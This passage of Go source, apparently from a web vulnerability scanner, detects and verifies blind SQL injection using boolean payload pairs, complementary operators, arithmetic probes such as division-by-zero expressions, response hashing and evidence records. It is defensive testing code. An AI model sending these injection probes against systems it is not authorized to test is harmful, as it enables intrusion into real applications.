		differsFromTrue := bodyDiffRatio(normalizeVolatileFields(trueRR.Body),
			normalizeVolatileFields(controlRR.Response.Body)) >= 0.03
		if !matchesBase && !differsFromTrue {
			continue
		}

		proofRR := trueAttempt.RR
		if orientation < 0 && falseRR.StatusCode < 400 {
			p.Value = pair.falseVal
			proofRR.Response = falseRR
			proofRR.Request = falseAttempt.RR.Request
		}
		booleanProof := &verification.BooleanPairProof{
			BaselineHash:        booleanResponseHash(baseline.Response.Body),
			FirstTrueHash:       booleanResponseHash(trueRR.Body),
			FirstFalseHash:      booleanResponseHash(falseRR.Body),
			ReplayTrueHash:      booleanResponseHash(trueReplay.Response.Body),
			ReplayFalseHash:     booleanResponseHash(falseReplay.Response.Body),
			SecondTrueHash:      booleanResponseHash(secondTrue.Response.Body),
			SecondFalseHash:     booleanResponseHash(secondFalse.Response.Body),
			NativeControlHash:   booleanResponseHash(controlRR.Response.Body),
			ComplementTrueHash:  booleanResponseHash(complementTrueRR.Response.Body),
			ComplementFalseHash: booleanResponseHash(complementFalseRR.Response.Body),
			Orientation:         orientation,
			SameSurface:         true,
			NativeControlOK:     true,
		}
		f := r.verifyAndBuildWithCandidate(ctx, "sqli", trueAttempt.Target, p, baseline, proofRR, signal,
			false, false, "", "", func(candidate *verification.Candidate) {
				candidate.ExpectedEquivalent = true
				candidate.BooleanPairProof = booleanProof
				candidate.RequestedProofType = verification.ProofBooleanPair
				candidate.Observations = append(candidate.Observations,
					r.observation("sqli", trueAttempt.Target, verification.RoleFalseBranch, 1, falseAttempt.RR),
					r.observation("sqli", trueAttempt.Target, verification.RoleTrueBranch, 1, trueAttempt.RR),
					r.observation("sqli", trueAttempt.Target, verification.RoleFalseBranch, 2, falseReplay),
					r.observation("sqli", trueAttempt.Target, verification.RoleTrueBranch, 2, trueReplay),
					r.observation("sqli", trueAttempt.Target, verification.RoleTrueBranch, 3, secondTrue),
					r.observation("sqli", trueAttempt.Target, verification.RoleFalseBranch, 3, secondFalse),
					r.observation("sqli", trueAttempt.Target, verification.RoleNegativeControl, 1, controlRR),
					r.observation("sqli", trueAttempt.Target, verification.RoleTrueBranch, 4, complementTrueRR),
					r.observation("sqli", trueAttempt.Target, verification.RoleFalseBranch, 4, complementFalseRR),
				)
			})
		if f != nil {
			f.Description += " Confirmed with independent operand pairs, complementary comparison operators and a clean native-value control."
			f.Evidence.Verification.UpgradeReasons = append(f.Evidence.Verification.UpgradeReasons,
				"two_independent_boolean_pairs", "complementary_comparison_reproduced", "native_value_control_clean")
			var out []ModuleFinding
			if r.recordFinding(ctx, &out, f, "sqli", "boolean_pair_confirmed") {
				return out
			}
			return nil
		}
	}
	return nil
}

var sqliNumericEqualityRE = regexp.MustCompile(`['"]?\b[0-9]+['"]?\s*=\s*['"]?[0-9]+\b['"]?`)

func sqliComplementaryPair(pair sqliBooleanPair) (trueValue, falseValue string, ok bool) {
	reverse := func(value string) (string, bool) {
		span := sqliNumericEqualityRE.FindStringIndex(value)
		if span == nil {
			return "", false
		}
		comparison := strings.Replace(value[span[0]:span[1]], "=", "<>", 1)
		return value[:span[0]] + comparison + value[span[1]:], true
	}
	trueValue, trueOK := reverse(pair.falseVal)
	falseValue, falseOK := reverse(pair.trueVal)
	return trueValue, falseValue, trueOK && falseOK
}

func booleanResponseHash(body string) string {
	sum := sha256.Sum256([]byte(normalizeVolatileFields(body)))
	return fmt.Sprintf("%x", sum[:12])
}

func booleanPairOrientation(baseline, trueBody, falseBody string) int {
	trueDelta := sqliSemanticDiffRatio(normalizeVolatileFields(baseline), normalizeVolatileFields(trueBody))
	falseDelta := sqliSemanticDiffRatio(normalizeVolatileFields(baseline), normalizeVolatileFields(falseBody))
	if trueDelta+0.02 < falseDelta {
		return 1
	}
	if falseDelta+0.02 < trueDelta {
		return -1
	}
	return 0
}

func booleanSyntaxControl(value string) string {
	control := strings.NewReplacer(
		"XOR", "XQR",
		" OR ", " XR ",
		" AND ", " XND ",
		"--", "##",
	).Replace(value)
	return strings.ReplaceAll(control, "=", "~")
}

func isLikelySQLiParam(param string) bool {
	p := strings.ToLower(strings.TrimSpace(param))
	if p == "" {
		return false
	}
	switch p {
	case "_", "t", "ts", "timestamp", "cb", "cache", "nocache", "v", "ver", "version", "format":
		return false
	}
	return true
}

func (r *Runner) numericArithmeticSQLiProbe(ctx context.Context, target ScanTarget, baseline httpclient.RequestResponse) []ModuleFinding {
	if !isNumericTargetValue(target) {
		return nil
	}
	baseVal := nativeTargetValue(target)
	if baseVal == "" {
		baseVal = "1"
	}
	num, err := strconv.Atoi(baseVal)
	if err != nil {
		return nil
	}

	type arithmeticTest struct {
		identity1 string
		contrast1 string
		identity2 string
		contrast2 string
		variant   string
	}

	tests := []arithmeticTest{
		{
			identity1: fmt.Sprintf("%d/((6-4)*(2-1)-1)", num),
			contrast1: fmt.Sprintf("%d/((6-4)*(2-1)-2)", num), // division by zero
			identity2: fmt.Sprintf("(%d-0-0)", num),
			contrast2: fmt.Sprintf("(%d-999999)", num),
			variant:   "arithmetic_division_contrast",
		},
		{
			identity1: fmt.Sprintf("%d-0", num),
			contrast1: fmt.Sprintf("%d-1", num),
			identity2: fmt.Sprintf("%d*1", num),
			contrast2: fmt.Sprintf("%d*0", num),
			variant:   "arithmetic_subtraction_contrast",
		},
	}
	testsAttempted, requestsDelivered, stableOracles := 0, 0, 0
	defer func() {
		r.emitSQLiCoverage("sqli_arithmetic_probe_coverage", target, map[string]interface{}{
			"tests_available": len(tests), "tests_attempted": testsAttempted,
			"requests_delivered": requestsDelivered, "stable_oracles": stableOracles,
			"verification_skipped": false,
		})
	}()

	for _, tc := range tests {
		if ctx.Err() != nil {
			break
		}
		testsAttempted++
		id1Attempt, ok := r.sqliBestAttempt(ctx, target, tc.identity1, baseline.Response.Body)
		if !ok {
			continue
		}
		requestsDelivered++
		id1RR := id1Attempt.RR.Response
		if id1RR.StatusCode != baseline.Response.StatusCode {
			continue
		}
		if !sqliBodiesEquivalent(baseline.Response.Body, id1RR.Body) {
			continue
		}

		ct1Attempt, ok := r.sqliBestAttempt(ctx, target, tc.contrast1, baseline.Response.Body)
		if !ok {
			continue
		}
		requestsDelivered++
		ct1RR := ct1Attempt.RR.Response
		statusDiff := ct1RR.StatusCode != id1RR.StatusCode
		bodyDiff := sqliSemanticDiffRatio(normalizeVolatileFields(id1RR.Body), normalizeVolatileFields(ct1RR.Body)) >= 0.03
		if !statusDiff && !bodyDiff {
			continue
		}

		id2Attempt, ok := r.sqliBestAttempt(ctx, target, tc.identity2, baseline.Response.Body)
		if !ok {
			continue
		}
		requestsDelivered++
		id2RR := id2Attempt.RR.Response
		if id2RR.StatusCode != baseline.Response.StatusCode || !sqliBodiesEquivalent(id1RR.Body, id2RR.Body) {
			continue
		}

		ct2Attempt, ok := r.sqliBestAttempt(ctx, target, tc.contrast2, baseline.Response.Body)
		if !ok {
			continue
		}
		requestsDelivered++
		ct2RR := ct2Attempt.RR.Response
		statusDiff2 := ct2RR.StatusCode != id2RR.StatusCode
		bodyDiff2 := sqliSemanticDiffRatio(normalizeVolatileFields(id2RR.Body), normalizeVolatileFields(ct2RR.Body)) >= 0.03
		if !statusDiff2 && !bodyDiff2 {
			continue
		}

		// Re-run both orientations. The two independent expression families plus
		// this alternating replay make the oracle visible without claiming the
		// same confidence as a SQL-specific AND/OR predicate pair.
		idReplay, err := r.probeForModule(ctx, "sqli", id1Attempt.Target, tc.identity1)
		if err != nil || idReplay.Response.StatusCode != id1RR.StatusCode || !sqliBodiesEquivalent(id1RR.Body, idReplay.Response.Body) {
			continue
		}
		requestsDelivered++
		ctReplay, err := r.probeForModule(ctx, "sqli", ct1Attempt.Target, tc.contrast1)
		if err != nil || ctReplay.Response.StatusCode != ct1RR.StatusCode || !sqliBodiesEquivalent(ct1RR.Body, ctReplay.Response.Body) {
			continue
		}
		requestsDelivered++
		if !sqliBodiesEquivalent(id1RR.Body, id2RR.Body) || !sqliBodiesEquivalent(ct1RR.Body, ct2RR.Body) {
			continue
		}
		stableOracles++

		p := payloadgen.Payload{Value: tc.contrast1, VulnClass: "sqli", Family: "sqli", Variant: tc.variant, ExpectedSignal: "numeric_arithmetic_oracle"}
		proof := &verification.ArithmeticOracleProof{
			BaselineHash:      booleanResponseHash(baseline.Response.Body),
			FirstIdentityHash: booleanResponseHash(id1RR.Body), FirstContrastHash: booleanResponseHash(ct1RR.Body),
			ReplayIdentityHash: booleanResponseHash(idReplay.Response.Body), ReplayContrastHash: booleanResponseHash(ctReplay.Response.Body),
			SecondIdentityHash: booleanResponseHash(id2RR.Body), SecondContrastHash: booleanResponseHash(ct2RR.Body),
			SameSurface: true, StableOrientation: true,
		}
		candidate := verification.Candidate{
			ScanID: r.scanID, Title: "sqli on " + target.Parameter, VulnClass: "sqli",
			EndpointURL: target.EndpointURL, Method: target.Method, Parameter: target.Parameter,
			Payload: p.Value, Module: "sqli", Signal: "numeric_arithmetic_oracle",
			Baseline: snapshot(baseline.Response), Probe: snapshot(ct1Attempt.RR.Response),
			Reflection: &target.Profile, DirectTypedSignal: true,
			ProofPolicyVersion: verification.CurrentProofPolicyVersion,
			RequestedProofType: verification.ProofArithmeticOracle, ArithmeticProof: proof,
		}
		candidate.Observations = append(candidate.Observations,
			r.observation("sqli", target, verification.RoleNativeBaseline, 1, baseline),
			r.observation("sqli", target, verification.RoleTrueBranch, 1, id1Attempt.RR),
			r.observation("sqli", target, verification.RoleFalseBranch, 1, ct1Attempt.RR),
			r.observation("sqli", target, verification.RoleTrueBranch, 2, id2Attempt.RR),
			r.observation("sqli", target, verification.RoleFalseBranch, 2, ct2Attempt.RR),
			r.observation("sqli", target, verification.RoleTrueBranch, 3, idReplay),
			r.observation("sqli", target, verification.RoleFalseBranch, 3, ctReplay),
		)
		result := r.verifier.Verify(candidate)
		if result.Suppressed || !result.ProofSatisfied {
			r.recordVerificationOutcome(target, "sqli", "numeric_arithmetic_oracle", result)
			r.emitDiscovery("sqli", target, "arithmetic_evaluation_observed", "Stable arithmetic evaluation was observed but proof validation did not complete")
			continue
		}
		// This oracle is intentionally capped at Potential until SQL-specific
		// predicate, timing, OAST or runtime sink evidence corroborates it.
		result.Confidence = verification.Potential
		if result.Score < 0.55 || result.Score > 0.74 {
			result.Score = 0.60
		}
		result.UpgradeReasons = append(result.UpgradeReasons, "stable_numeric_arithmetic_oracle")
		f := &ModuleFinding{
			Title: findingtext.HumanTitle("sqli"), VulnClass: "sqli", Severity: severityFor("sqli", result.Confidence),
			Endpoint: target.EndpointURL, Parameter: target.Parameter, Location: target.Location, Confidence: result.Confidence,
			Description: findingtext.HumanDescription("sqli", "numeric_arithmetic_oracle", target.Parameter, target.EndpointURL, p.Value, p.Variant, target.Location),
			Evidence: Evidence{Module: "sqli", Signal: "numeric_arithmetic_oracle", Payload: p,
				Parameter: target.Parameter, Location: target.Location,
				ResponseMarkers: evidencemarkers.ForResponse(p.Value, "numeric_arithmetic_oracle", baseline.Response.Body, ct1Attempt.RR.Response.Body, ""),
				Request:         ct1Attempt.RR.Request, Response: ct1Attempt.RR.Response, Verification: result, DetectedAt: time.Now().UTC()},
		}
		var out []ModuleFinding
		if r.recordFinding(ctx, &out, f, "sqli", "numeric_arithmetic_oracle") {
			return out
		}
		return nil
	}
	return nil
}
